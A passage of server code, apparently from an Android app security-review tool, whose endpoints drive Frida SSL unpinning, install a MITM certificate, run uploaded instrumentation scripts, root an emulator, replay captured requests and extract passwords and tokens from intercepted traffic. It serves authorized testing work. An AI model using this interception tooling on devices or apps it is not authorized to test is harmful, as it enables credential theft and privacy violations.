    let body = {};
    try { body = await readBody(req); } catch { body = {}; }
    const reviewId = String(body.review_id || "");
    if (!deviceReviewMatches(reviewId)) {
      res.statusCode = 409;
      res.end(JSON.stringify({ error: deviceLeaseError() }));
      return;
    }
    if (!state.ready) {
      res.statusCode = 409;
      res.end(JSON.stringify({ error: "The device is not running." }));
      return;
    }
    const packageName = String(body.package || "").trim();
    if (!/^[A-Za-z][A-Za-z0-9_]*(\.[A-Za-z][A-Za-z0-9_]*)+$/.test(packageName)) {
      res.statusCode = 400;
      res.end(JSON.stringify({ error: "A valid package name is required." }));
      return;
    }
    const duration = Math.min(1800, Math.max(60, Number(body.duration) || 300));
    beginRun();
    try {
      const fridaReady = await ensureFrida();
      if (!fridaReady) {
        res.statusCode = 502;
        res.end(JSON.stringify({ error: state.fridaReason || "Frida could not be started." }));
        return;
      }
      await startMitm();
      const caInstalled = await installMitmCa();
      await setProxy(MITM_PORT);
      state.proxy = `${MITM_HOST}:${MITM_PORT}`;
      const safePackage = packageName.replace(/[^A-Za-z0-9._-]/g, "_");
      const log = `/tmp/frida-unpin-${safePackage}.log`;
      await run(["pkill", "-f", `frida -U -f ${packageName}`], { timeoutMs: 5000 }).catch(() => null);
      await run(["pkill", "-f", `frida -U -n ${packageName}`], { timeoutMs: 5000 }).catch(() => null);
      const scripts = "-l /app/frida/ssl-unpinning.js -l /app/frida/native-ssl-unpinning.js";
      const spawnCommand = `nohup frida -U -f ${packageName} ${scripts} -q -t ${duration} > ${log} 2>&1 &`;
      await run(["sh", "-c", spawnCommand], { timeoutMs: 10000 });
      await sleep(2500);
      let mode = "spawn";
      let logText = "";
      try { logText = fs.readFileSync(log, "utf8"); } catch { logText = ""; }
      if (/Failed to spawn|need Gadget|unable to connect|Failed to attach/i.test(logText)) {
        mode = "attach";
        await run(["sh", "-c", `monkey -p ${packageName} -c android.intent.category.LAUNCHER 1`], { timeoutMs: 30000 }).catch(() => null);
        await sleep(1500);
        const attachCommand = `nohup frida -U -n ${packageName} ${scripts} -q -t ${duration} >> ${log} 2>&1 &`;
        await run(["sh", "-c", attachCommand], { timeoutMs: 10000 });
      }
      res.statusCode = 200;
      res.end(JSON.stringify({
        ok: true,
        package: packageName,
        log,
        duration,
        mode,
        proxy: state.proxy,
        ca_installed: caInstalled,
        frida_ready: true,
      }));
    } catch (error) {
      res.statusCode = 502;
      res.end(JSON.stringify({ error: publicError(error) }));
    } finally {
      endRun();
    }
    return;
  }
  if (url.pathname === "/device/unpin/stop" && req.method === "POST") {
    let body = {};
    try { body = await readBody(req); } catch { body = {}; }
    const reviewId = String(body.review_id || "");
    if (!deviceReviewMatches(reviewId)) {
      res.statusCode = 409;
      res.end(JSON.stringify({ error: deviceLeaseError() }));
      return;
    }
    const packageName = String(body.package || "").trim();
    if (!/^[A-Za-z][A-Za-z0-9_]*(\.[A-Za-z][A-Za-z0-9_]*)+$/.test(packageName)) {
      res.statusCode = 400;
      res.end(JSON.stringify({ error: "A valid package name is required." }));
      return;
    }
    await run(["pkill", "-f", `frida -U -f ${packageName}`], { timeoutMs: 5000 }).catch(() => null);
    await run(["pkill", "-f", `frida -U -n ${packageName}`], { timeoutMs: 5000 }).catch(() => null);
    res.statusCode = 200;
    res.end(JSON.stringify({ ok: true }));
    return;
  }
  if (url.pathname === "/device/unpin/log" && req.method === "GET") {
    const log = String(url.searchParams.get("log") || "");
    if (!/^\/tmp\/frida-unpin-[A-Za-z0-9._-]+\.log$/.test(log)) {
      res.statusCode = 400;
      res.end(JSON.stringify({ error: "Invalid log path." }));
      return;
    }
    try {
      const text = fs.readFileSync(log, "utf8").split(/\r?\n/).slice(-200).join("\n");
      res.statusCode = 200;
      res.end(JSON.stringify({ log, tail: text }));
    } catch {
      res.statusCode = 404;
      res.end(JSON.stringify({ error: "Log not found." }));
    }
    return;
  }
  if (url.pathname === "/device/frida/scripts" && req.method === "GET") {
    const reviewId = String(url.searchParams.get("review_id") || "");
    if (!deviceReviewMatches(reviewId)) {
      res.statusCode = 409;
      res.end(JSON.stringify({ error: deviceLeaseError() }));
      return;
    }
    res.statusCode = 200;
    res.end(JSON.stringify({ scripts: listFridaScripts(reviewId) }));
    return;
  }
  if (url.pathname === "/device/frida/upload" && req.method === "POST") {
    let body = {};
    try { body = await readBody(req); } catch (error) {
      res.statusCode = 400;
      res.end(JSON.stringify({ error: publicError(error) }));
      return;
    }
    const reviewId = String(body.review_id || "");
    if (!deviceReviewMatches(reviewId)) {
      res.statusCode = 409;
      res.end(JSON.stringify({ error: deviceLeaseError() }));
      return;
    }
    if (!state.ready) {
      res.statusCode = 409;
      res.end(JSON.stringify({ error: "The device is not running." }));
      return;
    }
    const name = safeFridaScriptName(body.filename);
    const content = String(body.content || "");
    if (!content.trim()) {
      res.statusCode = 400;
      res.end(JSON.stringify({ error: "The payload is empty." }));
      return;
    }
    if (content.includes("\u0000")) {
      res.statusCode = 400;
      res.end(JSON.stringify({ error: "The payload must be a text JavaScript file." }));
      return;
    }
    const size = Buffer.byteLength(content, "utf8");
    if (size > 512 * 1024) {
      res.statusCode = 413;
      res.end(JSON.stringify({ error: "The payload must be 512 KB or smaller." }));
      return;
    }
    if (fs.existsSync(path.join(FRIDA_DIR, name))) {
      res.statusCode = 409;
      res.end(JSON.stringify({ error: `A built-in script already uses ${name}. Choose another name.` }));
      return;
    }
    try {
      const directory = fridaUploadDir(reviewId);
      fs.mkdirSync(directory, { recursive: true });
      const destination = path.join(directory, name);
      const replaced = fs.existsSync(destination);
      fs.writeFileSync(destination, content, "utf8");
      res.statusCode = 200;
      res.end(JSON.stringify({ ok: true, name, path: destination, size, replaced }));
    } catch (error) {
      res.statusCode = 502;
      res.end(JSON.stringify({ error: publicError(error) }));
    }
    return;
  }
  if (url.pathname === "/device/file-hub" && req.method === "POST") {
    let body = {};
    try { body = await readBody(req); } catch { body = {}; }
    const reviewId = String(body.review_id || "");
    const helperId = String(body.helper_id || "");
    if (!deviceReviewMatches(reviewId)) {
      res.statusCode = 409;
      res.end(JSON.stringify({ error: deviceLeaseError() }));
      return;
    }
    if (!/^helper-[A-Za-z0-9-]+$/.test(helperId)) {
      res.statusCode = 400;
      res.end(JSON.stringify({ error: "A valid helper_id is required." }));
      return;
    }
    const helperDir = path.join(DATA_DIR, "reviews", reviewId, "helper-apks");
    const apkPath = path.join(helperDir, `${helperId}.apk`);
    if (!fs.existsSync(apkPath)) {
      res.statusCode = 404;
      res.end(JSON.stringify({ error: "The helper APK was not found for this review." }));
      return;
    }
    try {
      if (activeFileHub) {
        activeFileHub.server.close();
        activeFileHub = null;
      }
      const server = http.createServer((request, response) => {
        if (request.url !== "/update.apk" && request.url !== "/") {
          response.statusCode = 404;
          response.end("not found");
          return;
        }
        const stat = fs.statSync(apkPath);
        response.setHeader("Content-Type", "application/vnd.android.package-archive");
        response.setHeader("Content-Length", String(stat.size));
        fs.createReadStream(apkPath).pipe(response);
      });
      await new Promise((resolve, reject) => {
        server.once("error", reject);
        server.listen(0, "0.0.0.0", resolve);
      });
      const port = server.address().port;
      const ttl = Math.max(30, Math.min(900, Number(body.ttl_seconds) || 300));
      const timer = setTimeout(() => {
        try { server.close(); } catch { /* ignore */ }
        if (activeFileHub?.server === server) activeFileHub = null;
      }, ttl * 1000);
      timer.unref?.();
      activeFileHub = { server, timer, path: apkPath, port };
      res.statusCode = 200;
      res.end(JSON.stringify({
        url: `http://10.0.2.2:${port}/update.apk`,
        port,
        sha256: sha256File(apkPath),
        size: fs.statSync(apkPath).size,
        ttl_seconds: ttl,
      }));
    } catch (error) {
      res.statusCode = 502;
      res.end(JSON.stringify({ error: publicError(error) }));
    }
    return;
  }
  if (url.pathname === "/device/frida/probe" && req.method === "POST") {
    let body = {};
    try { body = await readBody(req); } catch { body = {}; }
    const reviewId = String(body.review_id || "");
    if (!deviceReviewMatches(reviewId)) {
      res.statusCode = 409;
      res.end(JSON.stringify({ error: deviceLeaseError() }));
      return;
    }
    if (!state.ready) {
      res.statusCode = 409;
      res.end(JSON.stringify({ error: "The device is not running." }));
      return;
    }
    const packageName = String(body.package || "").trim();
    if (!/^[A-Za-z][A-Za-z0-9_]*(\.[A-Za-z][A-Za-z0-9_]*)+$/.test(packageName)) {
      res.statusCode = 400;
      res.end(JSON.stringify({ error: "A valid package name is required." }));
      return;
    }
    const script = String(body.script || "");
    if (!script.trim()) {
      res.statusCode = 400;
      res.end(JSON.stringify({ error: "The Frida probe script is empty." }));
      return;
    }
    if (Buffer.byteLength(script, "utf8") > 128 * 1024) {
      res.statusCode = 413;
      res.end(JSON.stringify({ error: "The Frida probe script must be 128 KB or smaller." }));
      return;
    }
    const duration = Math.max(10, Math.min(120, Number(body.duration) || 45));
    const launchActivity = String(body.launch_activity || "").trim();
    if (launchActivity && !/^[A-Za-z0-9_.]+\/[A-Za-z0-9_.$]+$/.test(launchActivity)) {
      res.statusCode = 400;
      res.end(JSON.stringify({ error: "launch_activity must use the package/class form." }));
      return;
    }
    beginRun();
    try {
      const fridaReady = await ensureFrida();
      if (!fridaReady) {
        res.statusCode = 502;
        res.end(JSON.stringify({ error: state.fridaReason || "Frida could not be started." }));
        return;
      }
      const directory = fridaUploadDir(reviewId);
      fs.mkdirSync(directory, { recursive: true });
      const file = path.join(directory, `probe-${Date.now()}.js`);
      fs.writeFileSync(file, script, "utf8");
      await stopFridaSessions(packageName);
      const requestedMode = body.mode === "attach" ? "attach" : "spawn";
      let mode = requestedMode;
      let result = null;
      let output = "";
      if (mode === "spawn") {
        result = await run(
          ["frida", "-U", "-f", packageName, "-l", file, "-q", "-t", String(duration)],
          { timeoutMs: (duration + 30) * 1000, maxOutput: 120000 },
        );
        output = `${result.stdout || ""}\n${result.stderr || ""}`.trim();
        if (!/HELIOSCAN_OTA_|HELIOSCAN_PROBE_/.test(output)
          && /Failed to spawn|timed out while waiting|unable to connect|Failed to attach/i.test(output)) {
          mode = "attach";
        }
      }
      if (mode === "attach") {
        // Release builds and Flutter apps can miss frida's spawn handshake.
        // Launch normally, wait for the process, then attach.
        await adb(["shell", "am", "force-stop", packageName], { timeoutMs: 15000 }).catch(() => null);
        let launch = launchActivity
          ? await adb(["shell", "am", "start", "-W", "-n", launchActivity], { timeoutMs: 30000 }).catch(() => null)
          : null;
        if (!launch || /Error|Exception|not found|Unable/i.test(`${launch?.stdout || ""} ${launch?.stderr || ""}`)) {
          // Flutter apps often have no resolvable MAIN/LAUNCHER; try the
          // conventional explicit activity before giving up.
          for (const component of [`${packageName}/.MainActivity`, `${packageName}/${packageName}.MainActivity`]) {
            launch = await adb(["shell", "am", "start", "-W", "-n", component], { timeoutMs: 30000 }).catch(() => null);
            if (/Status: ok|Starting:/i.test(`${launch?.stdout || ""} ${launch?.stderr || ""}`)) break;
          }
        }
        if (!launch || /Error|Exception|not found|Unable/i.test(`${launch?.stdout || ""} ${launch?.stderr || ""}`)) {
          launch = await adb(
            ["shell", "am", "start", "-W", "-a", "android.intent.action.MAIN", "-c", "android.intent.category.LAUNCHER", "-p", packageName],
            { timeoutMs: 30000 },
          ).catch(() => null);
        }
        let launchText = `${launch?.stdout || ""} ${launch?.stderr || ""}`.replace(/\s+/g, " ").trim();
        if (!launchText || /Error|Exception|not found|Unable/i.test(launchText)) {
          const monkey = await adb(
            ["shell", "monkey", "-p", packageName, "-c", "android.intent.category.LAUNCHER", "1"],
            { timeoutMs: 30000 },
          ).catch(() => null);
          launchText = `${launchText} | monkey: ${`${monkey?.stdout || ""} ${monkey?.stderr || ""}`.replace(/\s+/g, " ").trim()}`.trim();
        }
        output = `HELIOSCAN_LAUNCH ${launchText}\n${output}`.trim();
        let pid = "";
        for (let attempt = 0; attempt < 20; attempt += 1) {
          const check = await adb(["shell", "pidof", packageName], { timeoutMs: 10000 }).catch(() => null);
          pid = String(check?.stdout || "").trim();
          if (pid) break;
          await sleep(1000);
        }
        if (pid) await sleep(1500);
        result = await run(
          ["frida", "-U", "-n", packageName, "-l", file, "-q", "-t", String(duration)],
          { timeoutMs: (duration + 30) * 1000, maxOutput: 120000 },
        );
        output = `${output}\n${result.stdout || ""}\n${result.stderr || ""}`.trim();
        if (!pid) output = `${output}\nHELIOSCAN_APP_NOT_RUNNING`;
      }
      res.statusCode = 200;
      res.end(JSON.stringify({
        ok: result.code === 0,
        mode,
        script_path: file,
        exit_code: result.code,
        output: output.slice(0, 120000),
        duration_ms: result.duration_ms,
        timed_out: result.code !== 0 && !output,
      }));
    } catch (error) {
      res.statusCode = 502;
      res.end(JSON.stringify({ error: publicError(error) }));
    } finally {
      endRun();
    }
    return;
  }
  if (url.pathname === "/device/frida/chain" && req.method === "POST") {
    let body = {};
    try { body = await readBody(req); } catch { body = {}; }
    const reviewId = String(body.review_id || "");
    if (!deviceReviewMatches(reviewId)) {
      res.statusCode = 409;
      res.end(JSON.stringify({ error: deviceLeaseError() }));
      return;
    }
    if (!state.ready) {
      res.statusCode = 409;
      res.end(JSON.stringify({ error: "The device is not running." }));
      return;
    }
    const packageName = String(body.package || "").trim();
    if (!/^[A-Za-z][A-Za-z0-9_]*(\.[A-Za-z][A-Za-z0-9_]*)+$/.test(packageName)) {
      res.statusCode = 400;
      res.end(JSON.stringify({ error: "A valid package name is required." }));
      return;
    }
    const requested = Array.isArray(body.scripts) ? body.scripts.map((name) => String(name || "").trim()).filter(Boolean) : [];
    if (!requested.length) {
      res.statusCode = 400;
      res.end(JSON.stringify({ error: "Add at least one Frida script to the chain." }));
      return;
    }
    if (requested.length > 12) {
      res.statusCode = 400;
      res.end(JSON.stringify({ error: "A Frida chain can load at most 12 scripts." }));
      return;
    }
    const expanded = expandFridaScripts(requested);
    const scripts = [];
    for (const name of expanded) {
      const scriptPath = resolveFridaScript(name, reviewId);
      if (!scriptPath) {
        res.statusCode = 400;
        res.end(JSON.stringify({ error: `Frida script ${name} is not available.` }));
        return;
      }
      scripts.push({ name, path: scriptPath });
    }
    const duration = Math.min(1800, Math.max(30, Number(body.duration) || 300));
    beginRun();
    try {
      const fridaReady = await ensureFrida();
      if (!fridaReady) {
        res.statusCode = 502;
        res.end(JSON.stringify({ error: state.fridaReason || "Frida could not be started." }));
        return;
      }
      const safePackage = packageName.replace(/[^A-Za-z0-9._-]/g, "_");
      const log = `/data/frida-logs/frida-chain-${safePackage}-${Date.now()}.log`;
      await run(["sh", "-c", "mkdir -p /data/frida-logs"], { timeoutMs: 10000 });
      await stopFridaSessions(packageName);
      const spawnArgs = ["frida", "-U", "-f", packageName];
      for (const script of scripts) spawnArgs.push("-l", script.path);
      spawnArgs.push("-q", "-t", String(duration));
      const spawnCommand = `nohup ${spawnArgs.map(shellQuote).join(" ")} > ${shellQuote(log)} 2>&1 &`;
      await run(["sh", "-c", spawnCommand], { timeoutMs: 10000 });
      await sleep(2500);
      let mode = "spawn";
      let logText = "";
      try { logText = fs.readFileSync(log, "utf8"); } catch { logText = ""; }
      // Frida's spawn path can start an arm64-only app as x86_64 on a
      // native-bridge emulator, which kills React Native when SoLoader cannot
      // find libreactnative.so. Fall back to a normal launch plus attach, the
      // same recovery the module runner uses.
      const chainSpawnFailure = /Failed to spawn|need Gadget|unable to connect|Failed to attach/i;
      const chainSpawnCrash = /Process crashed|FATAL EXCEPTION|couldn't find DSO|libreactnative\.so/i;
      if (chainSpawnFailure.test(logText) || chainSpawnCrash.test(logText)) {
        mode = "attach";
        await run(["sh", "-c", `monkey -p ${packageName} -c android.intent.category.LAUNCHER 1`], { timeoutMs: 30000 }).catch(() => null);
        await sleep(1500);
        const attachArgs = ["frida", "-U", "-n", packageName];
        for (const script of scripts) attachArgs.push("-l", script.path);
        attachArgs.push("-q", "-t", String(duration));
        const attachCommand = `nohup ${attachArgs.map(shellQuote).join(" ")} >> ${shellQuote(log)} 2>&1 &`;
        await run(["sh", "-c", attachCommand], { timeoutMs: 10000 });
      }
      res.statusCode = 200;
      res.end(JSON.stringify({
        ok: true,
        package: packageName,
        scripts: scripts.map((script) => script.name),
        log,
        duration,
        mode,
        frida_ready: true,
      }));
    } catch (error) {
      res.statusCode = 502;
      res.end(JSON.stringify({ error: publicError(error) }));
    } finally {
      endRun();
    }
    return;
  }
  if (url.pathname === "/device/frida/stop" && req.method === "POST") {
    let body = {};
    try { body = await readBody(req); } catch { body = {}; }
    const reviewId = String(body.review_id || "");
    if (!deviceReviewMatches(reviewId)) {
      res.statusCode = 409;
      res.end(JSON.stringify({ error: deviceLeaseError() }));
      return;
    }
    const packageName = String(body.package || "").trim();
    if (!/^[A-Za-z][A-Za-z0-9_]*(\.[A-Za-z][A-Za-z0-9_]*)+$/.test(packageName)) {
      res.statusCode = 400;
      res.end(JSON.stringify({ error: "A valid package name is required." }));
      return;
    }
    await stopFridaSessions(packageName);
    res.statusCode = 200;
    res.end(JSON.stringify({ ok: true, package: packageName }));
    return;
  }
  if (url.pathname === "/device/frida" && req.method === "POST") {
    let body = {};
    try { body = await readBody(req); } catch { body = {}; }
    const reviewId = String(body.review_id || "");
    if (!deviceReviewMatches(reviewId)) {
      res.statusCode = 409;
      res.end(JSON.stringify({ error: deviceLeaseError() }));
      return;
    }
    if (!state.ready) {
      res.statusCode = 409;
      res.end(JSON.stringify({ error: "The device is not running." }));
      return;
    }
    const action = String(body.action || "start");
    beginRun();
    try {
      if (action === "stop") {
        await stopFrida();
        res.statusCode = 200;
        res.end(JSON.stringify({ ok: true, frida_ready: false }));
        return;
      }
      const ready = await ensureFrida();
      res.statusCode = 200;
      res.end(JSON.stringify({ ok: ready, frida_ready: ready, reason: state.fridaReason || null }));
    } catch (error) {
      res.statusCode = 502;
      res.end(JSON.stringify({ error: publicError(error) }));
    } finally {
      endRun();
    }
    return;
  }
  if ((url.pathname === "/device/root" || url.pathname === "/device/unroot") && req.method === "POST") {
    let body = {};
    try { body = await readBody(req); } catch { body = {}; }
    const reviewId = String(body.review_id || "");
    if (!deviceReviewMatches(reviewId)) {
      res.statusCode = 409;
      res.end(JSON.stringify({ error: deviceLeaseError() }));
      return;
    }
    if (!state.ready) {
      res.statusCode = 409;
      res.end(JSON.stringify({ error: "The device is not running." }));
      return;
    }
    if (state.mode !== "emulator") {
      res.statusCode = 409;
      res.end(JSON.stringify({ error: "Root is only available on the default emulator." }));
      return;
    }
    const action = url.pathname === "/device/root" ? "root" : "unroot";
    beginRun();
    try {
      const result = await adb([action], { timeoutMs: 30000 });
      await sleep(2000);
      await adb(["wait-for-device"], { timeoutMs: 30000 });
      let rooted = false;
      if (action === "root") {
        const id = await adb(["shell", "id"], { timeoutMs: 15000 }).catch(() => null);
        rooted = /uid=0\(root\)/.test(String(id?.stdout || ""));
      }
      state.rooted = rooted;
      state.fridaReady = false;
      state.fridaServer = null;
      res.statusCode = 200;
      res.end(JSON.stringify({
        ok: result.code === 0,
        rooted,
        action,
        stdout: truncate(result.stdout, 4000),
        stderr: truncate(result.stderr, 4000),
      }));
    } catch (error) {
      res.statusCode = 502;
      res.end(JSON.stringify({ error: publicError(error) }));
    } finally {
      endRun();
    }
    return;
  }
  if (url.pathname === "/device/stop" && req.method === "POST") {
    let body = {};
    try { body = await readBody(req); } catch { body = {}; }
    const reviewId = String(body.review_id || "").trim();
    if (!reviewId) {
      res.statusCode = 400;
      res.end(JSON.stringify({ error: "review_id is required to stop the shared device." }));
      return;
    }
    if (!deviceReviewMatches(reviewId)) {
      res.statusCode = 409;
      res.end(JSON.stringify({ error: deviceLeaseError() }));
      return;
    }
    state.manualStop = true;
    try { await stopEmulator("device view stop"); } catch { /* best effort */ }
    state.deviceReviewId = null;
    res.statusCode = 200;
    res.end(JSON.stringify(deviceHealth()));
    return;
  }
  if (url.pathname === "/device/mitm/log" && req.method === "GET") {
    const reviewId = url.searchParams.get("review_id") || "";
    if (!deviceReviewMatches(reviewId)) {
      res.statusCode = 409;
      res.end(JSON.stringify({ error: deviceLeaseError() }));
      return;
    }
    const lines = Math.min(500, Math.max(1, Number(url.searchParams.get("lines")) || 100));
    const includeNoise = ["1", "true"].includes(String(url.searchParams.get("include_noise") || "").toLowerCase());
    try {
      const text = fs.readFileSync(MITM_CAPTURE, "utf8");
      const all = text.trim().split(/\r?\n/).filter(Boolean);
      const visible = includeNoise ? all : all.filter((line) => !isMitmNoise(line));
      // The MITM log is an operator terminal. Return the captured lines as-is
      // so passwords, tokens, and request bodies remain visible for analysis.
      res.statusCode = 200;
      res.end(JSON.stringify({
        ok: true,
        count: all.length,
        visible: visible.length,
        noise_filtered: all.length - visible.length,
        include_noise: includeNoise,
        lines: visible.slice(-lines),
        path: MITM_CAPTURE,
      }));
    } catch (error) {
      if (error?.code === "ENOENT") {
        res.statusCode = 200;
        res.end(JSON.stringify({ ok: true, count: 0, lines: [], path: MITM_CAPTURE, detail: "No MITM traffic captured yet." }));
      } else {
        res.statusCode = 500;
        res.end(JSON.stringify({ error: publicError(error) }));
      }
    }
    return;
  }
  if (url.pathname === "/device/mitm/secrets" && req.method === "GET") {
    const reviewId = url.searchParams.get("review_id") || "";
    if (!deviceReviewMatches(reviewId)) {
      res.statusCode = 409;
      res.end(JSON.stringify({ error: deviceLeaseError() }));
      return;
    }
    try {
      const secrets = extractNetworkSecrets(readMitmCapture());
      res.statusCode = 200;
      res.end(JSON.stringify({ ok: true, count: secrets.length, secrets }));
    } catch (error) {
      res.statusCode = 500;
      res.end(JSON.stringify({ error: publicError(error) }));
    }
    return;
  }
  if (url.pathname === "/device/proxy/flows" && req.method === "GET") {
    const reviewId = url.searchParams.get("review_id") || "";
    if (!deviceReviewMatches(reviewId)) {
      res.statusCode = 409;
      res.end(JSON.stringify({ error: deviceLeaseError() }));
      return;
    }
    const limit = Math.min(500, Math.max(1, Number(url.searchParams.get("limit")) || 200));
    const includeNoise = ["1", "true"].includes(String(url.searchParams.get("include_noise") || "").toLowerCase());
    try {
      const records = readMitmCapture({ includeNoise: true })
        .map((record, index) => ({ ...record, id: record.id || `flow-${index + 1}` }))
        .filter((record) => record.url)
        .filter((record) => includeNoise || !isMitmNoise(JSON.stringify(record)));
      const flows = records.slice(-limit).map((record) => ({
        id: record.id,
        started_at: record.started_at || null,
        method: record.method || null,
        url: record.url,
        status: record.status ?? null,
        error: record.error || null,
        request_headers: record.request_headers || {},
        request_body: record.request_body || "",
        response_headers: record.response_headers || {},
        response_body: record.response_body || "",
        request_size: String(record.request_body || "").length,
        response_size: String(record.response_body || "").length,
      }));
      res.statusCode = 200;
      res.end(JSON.stringify({ ok: true, count: flows.length, total: records.length, flows }));
    } catch (error) {
      res.statusCode = 500;
      res.end(JSON.stringify({ error: publicError(error) }));
    }
    return;
  }
  if (url.pathname === "/device/proxy/replay" && req.method === "POST") {
    const body = await readBody(req).catch((error) => ({ error }));
    if (body?.error) {
      res.statusCode = 400;
      res.end(JSON.stringify({ error: body.error.message || "Invalid request body." }));
      return;
    }
    const reviewId = String(body.review_id || "");
    if (!deviceReviewMatches(reviewId)) {
      res.statusCode = 409;
      res.end(JSON.stringify({ error: deviceLeaseError() }));
      return;
    }
    const method = String(body.method || "GET").toUpperCase();
    const target = String(body.url || "");
    if (!/^https?:\/\//i.test(target)) {
      res.statusCode = 400;
      res.end(JSON.stringify({ error: "Replay target must be an http(s) URL." }));
      return;
    }
    const targetUrl = new URL(target);
    if (["localhost", "127.0.0.1", "::1", "[::1]"].includes(targetUrl.hostname)) {
      targetUrl.hostname = "host.docker.internal";
    }
    if (replayHostBlocked(targetUrl.hostname)) {
      res.statusCode = 403;
      res.end(JSON.stringify({ error: "Replay to this host is blocked." }));
      return;
    }
    const headers = {};
    for (const [key, value] of Object.entries(body.headers && typeof body.headers === "object" ? body.headers : {})) {
      if (!/^[A-Za-z0-9-]+$/.test(key)) continue;
      if (/^(host|content-length|connection|transfer-encoding|accept-encoding)$/i.test(key)) continue;
      headers[key] = String(value).slice(0, 4000);
    }
    const controller = new AbortController();
    const timeoutMs = 20000;
    const timer = setTimeout(() => controller.abort(), timeoutMs);
    const started = Date.now();
    try {
      let replayUrl = targetUrl;
      try {
        const parsed = new URL(targetUrl);
        if (["localhost", "127.0.0.1", "::1", "[::1]"].includes(parsed.hostname)) {
          // Captured browser traffic often uses localhost. From inside the
          // runner container that points at the runner, not the host app.
          parsed.hostname = "host.docker.internal";
          replayUrl = parsed.href;
        }
      } catch { /* keep the original URL */ }
      const response = await fetch(replayUrl, {
        method,
        headers,
        body: ["GET", "HEAD"].includes(method) ? undefined : (body.body ? String(body.body).slice(0, 200000) : undefined),
        redirect: "manual",
        signal: controller.signal,
      });
      const responseBody = await readResponseText(response, 1024 * 1024);
      const text = truncate(responseBody.text, 200000);
      res.statusCode = 200;
      res.end(JSON.stringify({
        ok: true,
        status: response.status,
        status_text: response.statusText,
        headers: Object.fromEntries(response.headers.entries()),
        body: text,
        body_bytes: responseBody.bytes,
        body_truncated: responseBody.truncated,
        duration_ms: Date.now() - started,
        url: target,
        method,
      }));
    } catch (error) {
      res.statusCode = 502;
      res.end(JSON.stringify({ error: publicError(error), duration_ms: Date.now() - started }));
    } finally {
      clearTimeout(timer);
    }
    return;
  }
  if (url.pathname === "/device/h264" && req.method === "GET") {
    const reviewId = url.searchParams.get("review_id") || "";
    if (!deviceReviewMatches(reviewId)) {
      res.statusCode = 409;
      res.end(JSON.stringify({ error: deviceLeaseError() }));
      return;
    }
    if (!state.ready) {
      res.statusCode = 409;
      res.end(JSON.stringify({ error: "The device is not running." }));
      return;
    }
    if (state.streamClients >= 1) {
      res.statusCode = 429;
      res.end(JSON.stringify({ error: "A live view is already open for this device." }));
      return;
    }
    res.statusCode = 200;
    res.setHeader("Content-Type", "application/octet-stream");
    res.setHeader("Cache-Control", "no-store, max-age=0");
    res.setHeader("Pragma", "no-cache");
    res.setHeader("Connection", "close");
    res.flushHeaders?.();
    if (!startScrcpyStream(res)) {
      res.end(JSON.stringify({ error: "The live view limit was reached." }));
    }
    return;
  }
  if (url.pathname === "/device/screenshot") {
    const reviewId = url.searchParams.get("review_id") || "";
    if (!deviceReviewMatches(reviewId)) {
      res.statusCode = 409;
      res.end(JSON.stringify({ error: deviceLeaseError() }));
      return;
    }
    if (!state.ready) {
      res.statusCode = 409;
      res.end(JSON.stringify({ error: "The device is not running." }));
      return;
    }
    beginRun();
    try {
      const buffer = await deviceScreenshotBuffer();
      res.statusCode = 200;
      res.setHeader("Content-Type", "image/png");
      res.setHeader("Cache-Control", "no-store, max-age=0");
      res.setHeader("Pragma", "no-cache");
      res.end(buffer);
    } catch (error) {
      res.statusCode = 502;
      res.end(JSON.stringify({ error: publicError(error) }));
    } finally {
      endRun();
    }
    return;
  }
  if (url.pathname === "/device/input" && req.method === "POST") {
    let body;
    try { body = await readBody(req); } catch (error) {
      res.statusCode = 400;
      res.end(JSON.stringify({ error: publicError(error) }));
      return;
    }
    const reviewId = String(body.review_id || "");
    if (!deviceReviewMatches(reviewId)) {
      res.statusCode = 409;
      res.end(JSON.stringify({ error: deviceLeaseError() }));
      return;
    }
    if (!state.ready) {
      res.statusCode = 409;
      res.end(JSON.stringify({ error: "The device is not running." }));
      return;
    }
    const action = String(body.action || "");
    let argv = null;
    if (action === "tap") {
      const x = finiteCoordinate(body.x);
      const y = finiteCoordinate(body.y);
      if (x == null || y == null) {
        res.statusCode = 400;
        res.end(JSON.stringify({ error: "tap requires valid x and y coordinates." }));
        return;
      }
      argv = ["shell", "input", "tap", String(x), String(y)];
    } else if (action === "swipe") {
      const x1 = finiteCoordinate(body.x1);
      const y1 = finiteCoordinate(body.y1);
      const x2 = finiteCoordinate(body.x2);
      const y2 = finiteCoordinate(body.y2);
      if ([x1, y1, x2, y2].some((value) => value == null)) {
        res.statusCode = 400;
        res.end(JSON.stringify({ error: "swipe requires valid start and end coordinates." }));
        return;
      }
      const duration = Math.min(5000, Math.max(50, Math.round(Number(body.duration) || 300)));
      argv = ["shell", "input", "swipe", String(x1), String(y1), String(x2), String(y2), String(duration)];
    } else if (action === "key") {
      const keycode = String(body.keycode || "").toUpperCase();
      const allowed = new Set(["HOME", "BACK", "ENTER", "APP_SWITCH", "MENU", "POWER", "VOLUME_UP", "VOLUME_DOWN", "DEL", "TAB", "ESCAPE", "DPAD_UP", "DPAD_DOWN", "DPAD_LEFT", "DPAD_RIGHT", "DPAD_CENTER"]);
      if (!allowed.has(keycode)) {
        res.statusCode = 400;
        res.end(JSON.stringify({ error: "Unsupported key code." }));
        return;
      }
      argv = ["shell", "input", "keyevent", keycode];
    } else if (action === "text") {
      const text = String(body.text || "");
      if (!text || text.length > 200 || /[^\x20-\x7E]/.test(text)) {
        res.statusCode = 400;
        res.end(JSON.stringify({ error: "Text input is limited to 200 printable ASCII characters." }));
        return;
      }
      const quoted = `'${text.replace(/'/g, `'\\''`)}'`;
      argv = ["shell", `input text ${quoted}`];
    } else {
      res.statusCode = 400;
      res.end(JSON.stringify({ error: "Unsupported device action." }));
      return;
    }
    // Keep the scan suite from starting another heavy adb command while the
    // operator is tapping, swiping, or typing.
    state.interactiveUntil = Date.now() + 4000;
    beginRun();
    try {
      const result = await adb(argv, { timeoutMs: 30000 });
      if (result.code !== 0) {
        res.statusCode = 502;
        res.end(JSON.stringify({ error: String(result.stderr || "The device rejected the input.").slice(0, 300) }));
      } else {
        res.statusCode = 200;
        res.end(JSON.stringify({ ok: true }));
      }
    } finally {
      endRun();
    }
    return;
  }
  if (url.pathname === "/admin/restart" && req.method === "POST") {
    res.statusCode = 200;
    res.end(JSON.stringify({ ok: true, restarting: true }));
    setTimeout(() => process.exit(0), 500);
    return;
  }
  if (url.pathname === "/prewarm" && req.method === "POST") {
    let body = {};
    try { body = await readBody(req); } catch { body = {}; }
    if (state.ready && state.canSaveSnapshot === false) {
      // Saving from an emulator launched with -no-snapshot produces a
      // disk-only snapshot that quickboot cannot load. Fail loudly instead of
